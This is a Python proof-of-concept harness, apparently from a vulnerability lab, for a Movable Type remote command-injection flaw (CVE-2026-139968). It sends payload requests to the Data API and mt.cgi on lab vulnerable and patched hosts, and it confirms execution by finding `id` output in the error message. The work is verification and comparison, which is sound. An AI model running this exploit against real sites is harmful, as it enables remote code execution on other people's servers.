#!/usr/bin/env python3
# ruff: noqa: E501
"""Run the CVE-2026-139968 exploit against a Movable Type vhost and say, in writing, what it proved.

What this harness is for
------------------------
The lane's claim is narrow and has to be checkable: the same request, sent to two victims, gets two
different answers, and only one of them contains the output of a command the *victim* ran. `poc.py`
sends every request the lane declares to one arm's vhost, compares each reply with what
`app/arms/<arm>.json` says that arm answers (`check`), then sends the requests that carry the payload
and reports whether the answer is the injected command's output (`exploit`). `both` runs the pair and
writes the run directory the ledger cites:

    data/lab/poc-runs/CVE-2026-139968-<stamp>/run-command.txt        this command, verbatim
    .../check-vuln.txt, check-patched.txt                             every declared route vs its table
    .../exploit-direct-vuln.txt, ...-patched.txt                      the payload requests + verdicts
    .../arms.json                                                     both arms' measured summaries
    lab/mt-139968/measurements.json                                   the numbers gen_store_entry quotes

Why `check` and `exploit` are separate commands
-----------------------------------------------
`check` answers "does this victim answer the way the entry's fixture list says" - it is the
half of the evidence that stops a lane from declaring a vulnerability on a page nobody served
(lab/xdb-127507's and lab/mt-144980's shared lesson, and the reason the arm files and the vhost come
from one table). `exploit` answers "did the request run code". A lane that runs only `exploit` can
pass while the victim answers 404 to everything else; a lane that runs only `check` proves the
fixture list and never the finding. `both` runs both and writes one measurements.json, so the
`verify:` text in the store is generated from numbers produced in the same minute (friction-105).

Reading the answer, not just the status
---------------------------------------
The reference PoC reads `error.message` and accepts the text between the payload's two markers only
if it matches what the command prints - because Movable Type reports a 500 for many reasons and a
status code alone cannot distinguish "your payload ran" from "the CGI is broken". This harness does
the same thing against the value `app/mtlisting.py` records for `qx{id}` (the table the Containerfile
proves against the image's own perl), so `EXPLOITED` here means *the response carried the output of
`id` as printed by this victim*, not *the response was a 500*.

Usage
-----
    poc.py --mode both                       # both arms at their arms.tsv addresses (what a lane runs)
    poc.py --mode check   --arm vuln         # one arm, no files written
    poc.py --mode exploit --arm patched --target http://127.0.0.1:8193
    poc.py --mode both --out data/lab/poc-runs/CVE-2026-139968-20261228T000000Z
    poc.py --print-probes                    # the derived probe list, no requests sent
"""

from __future__ import print_function

import argparse
import hashlib
import json
import os
import re
import sys
from datetime import datetime, timezone

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(os.path.dirname(HERE))
sys.path.insert(0, HERE)

import gen_store_entry as GEN  # noqa: E402  the generator that owns the store entry and the arm table

APP = GEN.load_app()
ARMS = list(APP.ARMS)
MEASUREMENTS = os.path.join(HERE, "measurements.json")
DECEPTION_HEADER = "x-fleet-filter-deception"
# The request the reference PoC captured, used as *the* exploit row; the others are the rows whose
# kind says the payload is in the request (the POST-body form and the mt.cgi spellings).
REFERENCE_REQUEST = "GET /cgi-bin/mt/mt-data-api.cgi/v2/sites?" + APP.ITEMS_QUERY
# The route kinds that carry the payload in the request, as opposed to the plain list routes, the
# static files and the login redirects, which are asked by `check` and not by `exploit`.
PAYLOAD_KINDS = ("data_api_inject", "data_api_inject_body", "cms_filtered_list")


def now_iso():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def sha256_bytes(payload):
    return hashlib.sha256(payload).hexdigest()


def target_for(arm, override=None):
    """The URL to probe for an arm - an IP, never the `ff-apache02` name (lab/apps/movable-type.md)."""
    if override:
        return override.rstrip("/")
    return "http://%s:%d" % (GEN.ARM_TABLE[arm]["ip"], int(GEN.ARM_TABLE[arm]["port"]))


def ask(url, method="GET", target=None, body=None, source_address=None, timeout=10):
    """One HTTP exchange against `url`, returning (status, headers-lowercased, body-text).

    The Host header is taken from the URL's authority rather than hardcoded, which is what lets the
    same code talk to a victim at 10.20.0.226:8192 and to a gateway listener at 127.0.0.1:8838
    without a second code path (lab/trendnet-155980/poc.py's pattern). `source_address` exists because
    a gateway memoises the peer: 75 requests from one address are one request plus 74 cache hits
    (lab/xdb-127507's lesson, reproduced in lab/mt-144980/gw-ab.py).
    """
    try:
        from http.client import HTTPConnection
    except ImportError:  # pragma: no cover
        from httplib import HTTPConnection  # type: ignore
    scheme, _, rest = url.partition("://")
    authority = rest.split("/", 1)[0]
    host, _, port = authority.partition(":")
    connection = HTTPConnection(host, int(port or (443 if scheme == "https" else 80)), timeout=timeout,
                                source_address=(source_address, 0) if source_address else None)
    try:
        headers = {"Host": authority, "User-Agent": "curl/8.18.0", "Accept": "*/*"}
        if method.upper() in ("POST", "PUT", "PATCH") or body is not None:
            headers["Content-Length"] = str(len(body or ""))
            if "mt.cgi" in (target or ""):
                headers["Content-Type"] = "application/x-www-form-urlencoded"
        connection.request(method.upper(), target or "/", body, headers)
        response = connection.getresponse()
        payload = response.read().decode("utf-8", "replace")
        got = {}
        for name, value in (response.getheaders() if hasattr(response, "getheaders")
                            else response.getheaders()):
            got[name.lower()] = value
        return response.status, got, payload
    finally:
        connection.close()


def _local_source(host):
    """The address the OS would use for `host`, so binding it explicitly never fails."""
    import socket

    if host.startswith("127.") or host == "localhost":
        return "127.0.0.1"
    try:
        return socket.gethostbyname(host)
    except OSError:  # pragma: no cover
        return "127.0.0.1"


def classify(status, headers, body, arm):
    """What answered: the gateway's inline deception page, this vhost, or something else entirely.

    A gateway that answers inline does not forward, so the origin's headers are gone; the
    `X-Fleet-Filter-Deception` header is what distinguishes "the rule answered" from "the upstream
    answered", and a row that is neither is a row the A/B did not test (the reason lab/dotnet-142748
    counts `not-the-vhost-answer` rows instead of quietly dropping them).
    """
    deception = headers.get(DECEPTION_HEADER)
    if deception:
        return "gateway-inline:%s" % deception.split(";")[0]
    if headers.get("server", "").startswith(APP.SERVER):
        return "origin-%d" % status
    return "not-the-vhost-answer"


def arm_answers(arm):
    """The declared answers for one arm, as the table the vhost is built from."""
    return APP.load_arm(arm)


def answer_map(arm):
    """`{"GET /path": answer}` for every request the arm declares (gw-ab.py reads answers this way)."""
    return {"%s %s" % (route["method"], route["request"]): route["answer"]
            for route in arm_answers(arm)["routes"]}


def check(arm, url):
    """Send every request the arm declares and compare the replies against its table."""
    spec = arm_answers(arm)
    rows, mismatches = [], []
    for route in spec["routes"]:
        body = route.get("body", route.get("request_body", "")) or ""
        status, headers, payload = ask(url, route["method"], route["request"],
                                       body if route["method"].upper() != "GET" else None)
        declared = route["answer"]
        observed_sha = sha256_bytes(payload.encode("utf-8"))
        matches = status == declared["status"] and (
            observed_sha == declared["body_sha256"] or route["method"].upper() == "HEAD")
        row = {"method": route["method"], "request": route["request"], "group": route["group"],
               "variant": route["variant"], "declared_status": declared["status"],
               "observed_status": status, "declared_sha256": declared["body_sha256"],
               "observed_sha256": observed_sha, "bytes": len(payload.encode("utf-8")),
               "classification": classify(status, headers, payload, arm), "match": matches}
        rows.append(row)
        if not matches:
            mismatches.append("%s %s: observed %s/%s, declared %s/%s"
                              % (route["method"], route["request"], status, observed_sha[:12],
                                 declared["status"], declared["body_sha256"][:12]))
    summary = {"arm": arm, "version": spec["version"], "host": spec["host"], "ip": spec["ip"],
               "port": spec["port"], "image": spec["image"], "container": spec["container"],
               "target": url, "rows": len(rows), "matched": sum(1 for row in rows if row["match"]),
               "mismatches": mismatches[:10], "routes": rows}
    return summary


def error_message(body):
    """MT's `error.message` from a Data API / CMS JSON answer, or '' when the body is not one.

    The reference's PoC reads exactly this field (`check_impact`) rather than the raw body, because
    Movable Type answers with a 500 for several reasons and the finding lives in one string inside the
    envelope.
    """
    try:
        document = json.loads(body)
    except ValueError:
        return ""
    if not isinstance(document, dict):
        return ""
    error = document.get("error")
    if isinstance(error, dict) and isinstance(error.get("message"), str):
        return error["message"]
    if isinstance(error, str):
        return error
    return ""


def injected_output(body):
    """The text between the payload's markers, or '' when the body is not the injection's answer.

    The reference's PoC does the same thing (`check_impact`) and for the same reason: a 500 from a CGI
    is not evidence until the body carries the attacker's markers around something the *command*
    printed - it even refuses anything that does not start with `uid=`. MT's envelope is
    `{"error":{"code":500,"message":"<A><stdout>\n<B> at (eval 1) line 1.\n"}}`, so the field is read
    out of the JSON first (the raw body would carry `\\n` where the message carries a newline).
    """
    message = error_message(body)
    if not message:
        return ""
    match = re.search(re.escape(APP.MARK_A) + r"(.*?)" + re.escape(APP.MARK_B), message, re.S)
    if not match:
        return ""
    captured = match.group(1)
    # The command's own newline sits between the markers (`join(q{}, ...)` concatenates, and qx{} keeps
    # the trailing newline), so compare with it present or absent rather than guessing which the CGI kept.
    for known in sorted(APP.PERL_QX.values()):
        if captured in (known, known.rstrip("\n")):
            return captured.strip()
    return ""


def exploit(arm, url):
    """Send the payload requests to one arm and decide whether the arm executed them.

    The rows asked are every declared row whose kind says the payload travels in the request
    (`data_api_inject` for the query form across the nine endpoints the reference tested,
    `data_api_inject_body` for the POST form, `cms_filtered_list` for the Admin Panel spellings). The
    reference sent them all; the row the finding rests on is `GET /cgi-bin/mt/mt-data-api.cgi/v2/sites?...`,
    which is the request whose answer the reference recorded on both releases.
    """
    spec = arm_answers(arm)
    results = []
    for route in spec["routes"]:
        if route["kind"] not in PAYLOAD_KINDS or route["method"] == "HEAD":
            continue
        body = route.get("body", route.get("request_body", "")) or ""
        status, headers, payload = ask(url, route["method"], route["request"],
                                       body if route["method"].upper() == "POST" else None)
        results.append({
            "method": route["method"], "request": route["request"], "kind": route["kind"],
            "status": status, "sha256": sha256_bytes(payload.encode("utf-8")),
            "bytes": len(payload.encode("utf-8")),
            "body": payload if len(payload) <= 400 else payload[:400] + "...",
            "injected_output": injected_output(payload),
            "declared": {"status": route["answer"]["status"],
                         "sha256": route["answer"]["body_sha256"]},
            "classification": classify(status, headers, payload, arm),
        })
    executed = [row for row in results if row["injected_output"]]
    matching = [row for row in results if row["status"] == row["declared"]["status"]
                and row["sha256"] == row["declared"]["sha256"]]
    if arm == "vuln":
        verdict = "EXPLOITED" if executed else "NOT-EXPLOITED"
    else:
        verdict = ("NOT-VULNERABLE" if not executed and matching else
                   "STILL-EXPLOITABLE" if executed else "ANSWERS-BUT-MISMATCHED")
    summary = {"arm": arm, "version": spec["version"], "target": url, "verdict": verdict,
               "reference_request": REFERENCE_REQUEST,
               "reference_result": next((row for row in results if "%s %s" % (row["method"],
                                                                               row["request"])
                                        == REFERENCE_REQUEST), None),
               "executed_rows": len(executed), "rows": len(results),
               "matching_declared_rows": len(matching), "results": results}
    return summary


def render_check(summary):
    lines = ["# %s: every request app/arms/%s.json declares, sent to %s"
             % (now_iso(), summary["arm"], summary["target"]),
             "# arm %s (%s) container %s image %s" % (summary["arm"], summary["version"],
                                                      summary["container"], summary["image"]),
             "# %d of %d replies matched the declared status and body digest"
             % (summary["matched"], summary["rows"]), ""]
    for row in summary["routes"]:
        lines.append("%-6s %-86s %s %s  %s%s"
                     % (row["method"], row["request"][:86], row["declared_status"],
                        "OK " if row["match"] else "MISMATCH", row["classification"],
                        "" if row["match"] else " observed_sha=%s" % row["observed_sha256"][:12]))
    for line in summary["mismatches"]:
        lines.append("MISMATCH %s" % line)
    return "\n".join(lines) + "\n"


def render_exploit(summary):
    lines = ["# %s: the payload requests sent to %s (arm %s, %s)"
             % (now_iso(), summary["target"], summary["arm"], summary["version"]),
             "# verdict %s - %d of %d payload rows carried output the injected command produced"
             % (summary["verdict"], summary["executed_rows"], summary["rows"]),
             "# the request the reference PoC captured: %s" % summary["reference_request"], ""]
    reference = summary["reference_result"]
    if reference:
        lines.extend(["# reference request answer:",
                      "  status   %s (declared %s)" % (reference["status"], reference["declared"]["status"]),
                      "  sha256   %s (declared %s)" % (reference["sha256"][:12],
                                                       reference["declared"]["sha256"][:12]),
                      "  body     %s" % reference["body"],
                      "  injected %s" % (reference["injected_output"] or "(no command output in body)"),
                      ""])
    for row in summary["results"]:
        lines.append("%-6s %-86s %s %s injected=%s"
                     % (row["method"], row["request"][:86], row["status"],
                        "OK" if row["sha256"] == row["declared"]["sha256"] else "MISMATCH",
                        row["injected_output"] or "-"))
    return "\n".join(lines) + "\n"


def run_both(target_vuln, target_patched, out):
    """Run both arms, write the run directory and measurements.json, and return the numbers."""
    out = os.path.abspath(out)
    os.makedirs(os.path.join(out), exist_ok=True)
    measurements = {"cve": GEN.CVE, "run": os.path.relpath(out, REPO), "measured_at": now_iso(),
                    "stamp": os.path.basename(out), "app_sha256": GEN.sha256(GEN.APP_PATH),
                    "store_sha256": GEN.sha256(GEN.STORE) if os.path.exists(GEN.STORE) else "",
                    "arms": {}, "command": " ".join(sys.argv)}
    write_run_command(out, measurements["command"], target_vuln, target_patched)
    for arm, target in (("vuln", target_vuln), ("patched", target_patched)):
        checked = check(arm, target)
        exploited = exploit(arm, target)
        with open(os.path.join(out, "check-%s.txt" % arm), "w") as handle:
            handle.write(render_check(checked))
        with open(os.path.join(out, "exploit-direct-%s.txt" % arm), "w") as handle:
            handle.write(render_exploit(exploited))
        reference = exploited["reference_result"] or {}
        measurements["arms"][arm] = {
            "arm": arm, "version": checked["version"], "host": checked["host"], "ip": checked["ip"],
            "port": checked["port"], "image": checked["image"], "container": checked["container"],
            "target": target, "rows": checked["rows"], "matched": checked["matched"],
            "mismatches": checked["mismatches"],
            "probe_label": "the reference exploit request",
            "request": REFERENCE_REQUEST,
            "status": reference.get("status"), "bytes": reference.get("bytes"),
            "sha256": reference.get("sha256"),
            "command_stdout": reference.get("injected_output") or None,
            "verdict": exploited["verdict"],
            "payload_rows": exploited["rows"], "payload_executed_rows": exploited["executed_rows"],
        }
        measurements["arms"][arm]["check_sha256"] = GEN.sha256(
            os.path.join(out, "check-%s.txt" % arm))
        measurements["arms"][arm]["exploit_sha256"] = GEN.sha256(
            os.path.join(out, "exploit-direct-%s.txt" % arm))
    with open(os.path.join(out, "arms.json"), "w") as handle:
        json.dump(measurements, handle, indent=2, sort_keys=True)
        handle.write("\n")
    write_measurements(measurements)
    return measurements


def write_run_command(out, command, target_vuln, target_patched):
    """`run-command.txt` - the command, the targets and the tool digests, so a run can be re-run."""
    text = "\n".join([
        "command        %s" % command,
        "cwd            %s" % REPO,
        "interpreter    %s" % sys.executable,
        "cve            %s" % GEN.CVE,
        "lane           lab/mt-139968",
        "generator      %s (sha256 %s)" % (GEN.GENERATED_BY, GEN.sha256(os.path.join(HERE,
                                                                                       "gen_store_entry.py"))),
        "app            %s (sha256 %s)" % (GEN.APP_PATH, GEN.sha256(GEN.APP_PATH)),
        "store          %s (sha256 %s)" % (GEN.STORE, GEN.sha256(GEN.STORE) if os.path.exists(GEN.STORE)
                                           else "missing"),
        "target vuln    %s  (%s)" % (target_vuln, GEN.ARM_TABLE["vuln"]["image"]),
        "target patched %s  (%s)" % (target_patched, GEN.ARM_TABLE["patched"]["image"]),
        "reference      https://github.com/al4n4n/achilles-heel/tree/main/CVE-2026-139968",
        "reference req  %s" % REFERENCE_REQUEST,
        "",
    ])
    with open(os.path.join(out, "run-command.txt"), "w") as handle:
        handle.write(text)


def write_measurements(measurements):
    """Write measurements.json, with entry_sha256 set to the entry this measurement renders.

    The field is the sha256 of the store entry text these numbers produce, which is how
    app/arms/<arm>.json can cite the entry without the entry having to contain its own hash (the cycle
    lab/mt-144980 records, and which lab/trendnet-155980 breaks by deriving the digest in the
    generator instead of copying it). The value comes from `gen_store_entry.rendered_entry_sha256()`, so
    poc.py and gw-ab.py compute it the same way and `--check-app` can never see a stale value: the file
    is written once with the field blank, the digest of that rendering is filled in, and the file is
    written again - the entry text itself never mentions the field, so the second write is stable.
    """
    blank = dict(measurements)
    blank["entry_sha256"] = ""
    with open(MEASUREMENTS, "w") as handle:
        json.dump(blank, handle, indent=2, sort_keys=True)
        handle.write("\n")
    merged = dict(measurements)
    merged["entry_sha256"] = GEN.rendered_entry_sha256()
    with open(MEASUREMENTS, "w") as handle:
        json.dump(merged, handle, indent=2, sort_keys=True)
        handle.write("\n")
    print("wrote %s (entry_sha256 %s)" % (MEASUREMENTS, merged["entry_sha256"]))
    return merged


def main(argv=None):
    parser = argparse.ArgumentParser(description="CVE-2026-139968 direct-run PoC harness")
    parser.add_argument("--mode", choices=("check", "exploit", "both"), default="both")
    parser.add_argument("--arm", choices=ARMS, help="which arm, for --mode check|exploit")
    parser.add_argument("--target", help="URL to probe, for --mode check|exploit")
    parser.add_argument("--target-vuln", help="override the vuln arm's URL for --mode both")
    parser.add_argument("--target-patched", help="override the patched arm's URL for --mode both")
    parser.add_argument("--out", help="run directory to write (data/lab/poc-runs/<id>-<stamp>)")
    parser.add_argument("--print-probes", action="store_true",
                        help="print the probe list derived from the app's own route table and exit")
    args = parser.parse_args(argv)

    if args.print_probes:
        print(json.dumps(json.load(open(os.path.join(HERE, "session-probes.json"))), indent=2))
        return 0
    if args.mode == "both":
        if not args.out:
            args.out = os.path.join(REPO, "data", "lab", "poc-runs",
                                    "%s-%s" % (GEN.CVE, datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")))
        target_vuln = target_for("vuln", args.target_vuln)
        target_patched = target_for("patched", args.target_patched)
        measurements = run_both(target_vuln, target_patched, args.out)
        for arm in ARMS:
            entry = measurements["arms"][arm]
            print("%-8s %-9s %s:%s  %d/%d rows matched, reference request -> %s %s"
                  % (arm, entry["version"], entry["ip"], entry["port"], entry["matched"],
                     entry["rows"], entry["status"], entry["verdict"]))
        print("run directory: %s" % measurements["run"])
        return 0
    if not args.arm:
        parser.error("--mode check|exploit needs --arm")
    url = target_for(args.arm, args.target)
    if args.mode == "check":
        summary = check(args.arm, url)
        sys.stdout.write(render_check(summary))
        return 0 if summary["matched"] == summary["rows"] else 1
    summary = exploit(args.arm, url)
    sys.stdout.write(render_exploit(summary))
    return 0


if __name__ == "__main__":
    sys.exit(main())
